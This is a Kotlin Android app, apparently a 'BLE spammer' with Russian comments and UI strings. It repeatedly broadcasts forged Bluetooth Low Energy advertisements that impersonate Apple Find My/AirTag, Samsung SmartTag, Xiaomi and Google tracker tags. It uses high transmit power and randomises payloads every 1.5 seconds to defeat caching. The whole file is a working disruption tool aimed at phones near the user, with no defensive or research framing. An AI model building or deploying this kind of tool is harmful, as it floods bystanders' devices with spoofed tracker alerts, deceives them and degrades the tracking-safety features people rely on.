package com.ble.spammer

import android.Manifest
import android.bluetooth.BluetoothAdapter
import android.bluetooth.BluetoothManager
import android.bluetooth.le.AdvertiseCallback
import android.bluetooth.le.AdvertiseData
import android.bluetooth.le.AdvertiseSettings
import android.bluetooth.le.BluetoothLeAdvertiser
import android.content.pm.PackageManager
import android.os.Build
import android.os.Bundle
import android.widget.Button
import android.widget.TextView
import android.widget.Toast
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import androidx.core.content.ContextCompat
import java.util.Timer
import java.util.TimerTask

class MainActivity : AppCompatActivity() {

    private lateinit var btnStart: Button
    private lateinit var btnStop: Button
    private lateinit var tvStatus: TextView
    private lateinit var tvCounter: TextView

    private var advertiser: BluetoothLeAdvertiser? = null
    private var isAdvertising = false
    private var packetCount = 0
    private var timer: Timer? = null
    private var activeCallbacks = mutableListOf<AdvertiseCallback>()

    // Company IDs для разных производителей
    private val companyIds = listOf(
        0x004C to "Apple AirTag",
        0x02E0 to "Samsung SmartTag",
        0x038F to "Xiaomi Tracker",
        0x00E0 to "Google Find"
    )

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_main)

        btnStart = findViewById(R.id.btnStart)
        btnStop = findViewById(R.id.btnStop)
        tvStatus = findViewById(R.id.tvStatus)
        tvCounter = findViewById(R.id.tvCounter)

        btnStop.isEnabled = false

        btnStart.setOnClickListener { startSpam() }
        btnStop.setOnClickListener { stopSpam() }

        checkPermissions()
    }

    private fun checkPermissions() {
        val permissions = mutableListOf<String>()

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
            if (ContextCompat.checkSelfPermission(this, Manifest.permission.BLUETOOTH_ADVERTISE)
                != PackageManager.PERMISSION_GRANTED) {
                permissions.add(Manifest.permission.BLUETOOTH_ADVERTISE)
            }
            if (ContextCompat.checkSelfPermission(this, Manifest.permission.BLUETOOTH_CONNECT)
                != PackageManager.PERMISSION_GRANTED) {
                permissions.add(Manifest.permission.BLUETOOTH_CONNECT)
            }
            if (ContextCompat.checkSelfPermission(this, Manifest.permission.BLUETOOTH_SCAN)
                != PackageManager.PERMISSION_GRANTED) {
                permissions.add(Manifest.permission.BLUETOOTH_SCAN)
            }
        }

        if (ContextCompat.checkSelfPermission(this, Manifest.permission.ACCESS_FINE_LOCATION)
            != PackageManager.PERMISSION_GRANTED) {
            permissions.add(Manifest.permission.ACCESS_FINE_LOCATION)
        }

        if (permissions.isNotEmpty()) {
            ActivityCompat.requestPermissions(this, permissions.toTypedArray(), 100)
        }
    }

    private fun initBluetooth() {
        val bluetoothManager = getSystemService(BLUETOOTH_SERVICE) as BluetoothManager
        val adapter = bluetoothManager.adapter

        if (adapter == null || !adapter.isEnabled) {
            Toast.makeText(this, "Включи Bluetooth", Toast.LENGTH_LONG).show()
            return
        }

        advertiser = adapter.bluetoothLeAdvertiser
        if (advertiser == null) {
            Toast.makeText(this, "BLE не поддерживается", Toast.LENGTH_LONG).show()
        }
    }

    private fun startSpam() {
        initBluetooth()
        if (advertiser == null) return

        isAdvertising = true
        btnStart.isEnabled = false
        btnStop.isEnabled = true
        tvStatus.text = "🔥 СПАМ АКТИВЕН"
        packetCount = 0

        // Запускаем рекламу для всех типов устройств одновременно
        companyIds.forEach { (companyId, name) ->
            startAdvertisingForCompany(companyId, name)
        }

        // Таймер для смены payload (чтобы устройства не кэшировали)
        timer = Timer()
        timer?.scheduleAtFixedRate(object : TimerTask() {
            override fun run() {
                runOnUiThread {
                    tvCounter.text = "Пакетов отправлено: $packetCount"
                }
                // Перезапускаем рекламу с новым payload
                if (isAdvertising) {
                    stopAllAdvertising()
                    companyIds.forEach { (companyId, name) ->
                        startAdvertisingForCompany(companyId, name)
                    }
                }
            }
        }, 0, 1500) // Меняем payload каждые 1.5 секунды
    }

    private fun startAdvertisingForCompany(companyId: Int, name: String) {
        // Настройки: максимальная скорость
        val settings = AdvertiseSettings.Builder()
            .setAdvertiseMode(AdvertiseSettings.ADVERTISE_MODE_LOW_LATENCY)
            .setTxPowerLevel(AdvertiseSettings.ADVERTISE_TX_POWER_HIGH)
            .setConnectable(false)
            .build()

        // Генерируем случайный payload (имитация разных меток)
        val payload = generateRandomPayload(companyId)

        val data = AdvertiseData.Builder()
            .setIncludeDeviceName(false)
            .setIncludeTxPowerLevel(true)
            .addManufacturerData(companyId, payload)
            .build()

        val callback = object : AdvertiseCallback() {
            override fun onStartSuccess(settingsInEffect: AdvertiseSettings) {
                packetCount++
            }

            override fun onStartFailure(errorCode: Int) {
                // Игнорируем ошибки, пробуем снова
            }
        }

        activeCallbacks.add(callback)
        advertiser?.startAdvertising(settings, data, callback)
    }

    private fun generateRandomPayload(companyId: Int): ByteArray {
        return when (companyId) {
            0x004C -> { // Apple AirTag / Find My
                byteArrayOf(
                    0x12, 0x19, // Find My type
                    (0..255).random().toByte(),
                    (0..255).random().toByte(),
                    (0..255).random().toByte(),
                    (0..255).random().toByte(),
                    0x00, 0x00, 0x00, 0x00
                )
            }
            0x02E0 -> { // Samsung SmartTag
                byteArrayOf(
                    0x01,
                    (0..255).random().toByte(),
                    (0..255).random().toByte(),
                    (0..255).random().toByte(),
                    (0..255).random().toByte(),
                    (0..255).random().toByte(),
                    (0..255).random().toByte(),
                    (0..255).random().toByte()
                )
            }
            0x038F -> { // Xiaomi
                byteArrayOf(
                    0x08, 0x09,
                    (0..255).random().toByte(),
                    (0..255).random().toByte(),
                    (0..255).random().toByte(),
                    (0..255).random().toByte()
                )
            }
            0x00E0 -> { // Google
                byteArrayOf(
                    0x02,
                    (0..255).random().toByte(),
                    (0..255).random().toByte(),
                    (0..255).random().toByte(),
                    (0..255).random().toByte(),
                    (0..255).random().toByte()
                )
            }
            else -> byteArrayOf((0..255).random().toByte())
        }
    }

    private fun stopAllAdvertising() {
        activeCallbacks.forEach { callback ->
            try {
                advertiser?.stopAdvertising(callback)
            } catch (e: Exception) {
                // Игнорируем
            }
        }
        activeCallbacks.clear()
    }

    private fun stopSpam() {
        isAdvertising = false
        timer?.cancel()
        timer = null
        stopAllAdvertising()

        btnStart.isEnabled = true
        btnStop.isEnabled = false
        tvStatus.text = "⏹ Остановлено"
    }

    override fun onDestroy() {
        super.onDestroy()
        stopSpam()
    }
}
